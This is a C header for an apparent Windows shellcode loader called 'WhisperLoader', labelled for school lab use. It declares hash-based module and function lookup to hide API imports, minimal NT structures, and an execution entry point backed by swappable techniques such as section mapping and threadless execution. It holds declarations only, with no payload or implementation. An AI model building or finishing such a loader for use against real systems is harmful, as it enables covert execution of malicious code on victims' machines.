/*
 * runtime.h - WhisperLoader runtime API.
 * Generated project; authorized school lab use ONLY.
 *
 * Minimal own NT type definitions - winternl.h is intentionally never used.
 */
#ifndef WF_RUNTIME_H
#define WF_RUNTIME_H

#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <windows.h>

/* ---- minimal own NT types ---- */
typedef LONG NTSTATUS;

typedef struct _WF_UNICODE_STRING {
    USHORT Length;              /* bytes, NUL terminator excluded */
    USHORT MaximumLength;
    PWSTR  Buffer;
} WF_UNICODE_STRING, *PWF_UNICODE_STRING;

typedef struct _WF_SYSTEM_PROCESS_INFORMATION {
    ULONG NextEntryDelta;       /* byte offset to next record; 0 = last */
    /* remainder of the record is intentionally not walked */
} WF_SYSTEM_PROCESS_INFORMATION, *PWF_SYSTEM_PROCESS_INFORMATION;

typedef struct _WF_PROCESS_BASIC_INFORMATION {
    PVOID     Reserved1;
    PVOID     PebBaseAddress;
    PVOID     Reserved2[2];
    ULONG_PTR InheritedFromUniqueProcessId;
    PVOID     Reserved3;
} WF_PROCESS_BASIC_INFORMATION, *PWF_PROCESS_BASIC_INFORMATION;

/* information classes (subset used here) */
#define WF_ProcessBasicInformation  0
#define WF_SystemProcessInformation 5

/* ---- fallback access / protection constants (normally from winnt/winbase) ---- */
#ifndef SECTION_QUERY
#define SECTION_QUERY       0x0001
#define SECTION_MAP_WRITE   0x0002
#define SECTION_MAP_READ    0x0004
#define SECTION_MAP_EXECUTE 0x0008
#endif
#ifndef SEC_COMMIT
#define SEC_COMMIT 0x08000000
#endif
#ifndef EVENT_ALL_ACCESS
#define EVENT_ALL_ACCESS 0x001F0000L
#endif
#ifndef WT_EXECUTEINTIMERTHREAD
#define WT_EXECUTEINTIMERTHREAD 0x00000020
#endif

/* ---- runtime API ---- */
HMODULE     wf_find_module(unsigned long name_hash);
void*       wf_find_func(HMODULE mod, unsigned long func_hash);
void*       wf_kfunc(unsigned long func_hash);   /* kernel32!<func> by hash */
DWORD       wf_delay_ms(DWORD ms);
void        wf_dbg(const char* s);
int         wf_dbg_module(unsigned idx, char* nameout, unsigned namecap,
                          unsigned long* hashout, void** baseout);
void        wf_copy(void* dst, const void* src, unsigned long n);
void        wf_zero(void* dst, unsigned long n);

/* implemented by the selected technique file (section_map.c / flip.c / threadless.c) */
BOOL wf_exec(const BYTE* buf, DWORD len, void** rxBase, DWORD* rxLen);

#endif /* WF_RUNTIME_H */
